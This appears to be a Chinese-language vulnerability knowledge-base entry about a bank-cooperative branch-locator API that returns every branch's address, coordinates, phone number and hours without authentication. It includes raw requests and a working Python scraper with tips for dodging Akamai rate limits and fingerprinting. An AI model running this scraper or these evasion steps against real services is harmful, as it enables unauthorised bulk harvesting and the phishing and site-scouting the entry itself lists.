# /services/localizarAgencia 未授权批量枚举网点全量数据

## 目标端点
- `GET /services/localizarAgencia/itens-autocomplete`
- `GET /services/localizarAgencia/cooperativa/{coop}?tipoRegistro=AGENCIA`

两个端点均**完全匿名**可调用：无 Cookie、无 token、无验证码、无限流。

## 实测原始请求 / 回显（单条证据，已脱敏）

### A. 枚举字典
GET /services/localizarAgencia/itens-autocomplete HTTP/2
Host: <TARGET_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36

HTTP/2 200
Content-Type: application/json
（约 320KB，数组 11739 条）
[{"NOME":"0101-Sicredi ... RS"}, ..., {"NOME":"Assis Brasil-AC"}]

拆解：97 条为「四位编号-合作社名」，11642 条为「城市-州」。
即一次请求即取得全部合作社编号 —— 无需遍历/爆破。

### B. 单社网点明细
GET /services/localizarAgencia/cooperativa/0101?tipoRegistro=AGENCIA HTTP/2
Host: <TARGET_HOST>
User-Agent: <同上>

HTTP/2 200
[{"NOME":"0101 - <网点名>",
  "ENDERECO":"<街道>","NUMERO":"<门牌>",
  "TELEFONE":"(51) 2400-0202",
  "LATITUDE":"-29.497175","LONGITUDE":"-50.9926698",
  "HORAABERTURA":"09:00","HORAFECHAMENTO":"...","TIPO":"..."}, ...]
（本社 55 条）

### C. 全量遍历
97 个编号 × 间隔 3.2s → 97/97 HTTP 200，合计 3085 条；
按 (NOME,ENDERECO,NUMERO,LAT,LON) 去重后仍 3085 条；
带经纬度 3085（100%），带电话 2765（89.6%），全部带营业时间。
全程无 429/403，无封禁，耗时约 5 分钟。

## 批量脚本（tally.py 精简版）

```python
#!/usr/bin/env python3
# usage: python3 tally.py <TARGET_HOST>
import json, re, subprocess, sys, time

BASE = "https://" + sys.argv[1]
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36")

def get(path, out):
    """HTTP 一律走 curl：Akamai 会按 TLS 指纹处理 python-urllib，用 curl 更稳。"""
    r = subprocess.run(
        ["curl", "-sS", "--noproxy", "*", "-A", UA,
         "-o", out, "-w", "%{http_code}", BASE + path],
        capture_output=True, text=True)
    code = r.stdout.strip()
    try:
        data = json.load(open(out, encoding="utf-8"))
    except Exception:
        print(f"[!] {path} -> {code} (非 JSON)"); return []
    return data if isinstance(data, list) else []

# 1) 全量枚举字典
itens = get("/services/localizarAgencia/itens-autocomplete", "itens.json")
coops = sorted({m.group(1) for i in itens
                if isinstance(i, dict) and (m := re.match(r"^(\d{4})-", i.get("NOME", "")))})
print(f"[*] 字典 {len(itens)} 条，合作社编号 {len(coops)} 个")

# 2) 逐社拉明细
seen, fails = {}, []
for i, c in enumerate(coops, 1):
    rows = get(f"/services/localizarAgencia/cooperativa/{c}?tipoRegistro=AGENCIA", f"coop_{c}.json")
    if not rows:
        fails.append(c)
    for r in rows:
        key = (r.get("NOME"), r.get("ENDERECO"), r.get("NUMERO"),
               r.get("LATITUDE"), r.get("LONGITUDE"))
        seen[key] = r
    print(f"[{i}/{len(coops)}] coop {c}: {len(rows)} 条 (累计唯一 {len(seen)})")
    time.sleep(3.2)   # 规避 Akamai 限速

json.dump(list(seen.values()), open("all.json", "w", encoding="utf-8"), ensure_ascii=False)
print(f"[+] 唯一记录 {len(seen)} 条，失败社 {len(fails)} 个 {fails}")
```

## 判据
1. `itens-autocomplete` 无凭据 200，且条数在 1 万量级；
2. `cooperativa/<字典中的编号>` 无凭据 200，数组非空且含 LATITUDE/LONGITUDE/TELEFONE；
3. 遍历命中率≈100%（本例 97/97），去重前后条数一致，全程无 429/403；
4. 若返回 403 + HTML 拦截页 → Akamai 拦截，降速/Q 换 UA，不算漏洞不成立。

## 失败常见原因
- 本机挂代理/fake-ip → 必须 `curl --noproxy '*'`，否则得到假 200 与假空数组；
- 请求间隔 <3s → Akamai 429/403；
- 编号解析错：字典里「城市-州」条目（如 `Assis Brasil-AC`）不是合作社，不要拿去遍历；
- 目标换产品：先在前端 JS bundle 中搜 `localizarAgencia` / `cooperativa` / `itens-autocomplete` 等价路径。

## 影响与定级
- 竞品/地图数据爬取：全量网点地址、精确坐标、电话、营业时间一次导出；
- 组织架构暴露：97 个合作社编号 + 名称 = 该行内部组织划分；
- 社工面扩张：网点电话与精确位置可用于钓鱼/踩点；
- 无客户 PII、数据本身为对外公示网点信息 → 按 **low** 记录（不满足升级 high 的前置条件）。

## 与相邻条目差异
- kb `feign-uncaught-exception-bff-services-path-reflect-internal`（id 1415）：同域 `/services/localizarAgencia/...` 但走的是**非法输入触发 FeignException 泄内部后端 URL**，属 info-leak；本条走**合法输入 + 无鉴权**的数据批量导出，机理与定级都不同（且该条已注明 `cooperativa` 分支非法输入返回 `[]`，说明该分支对异常做了兜底，但**正常调用并不需要鉴权**——两个发现互补）。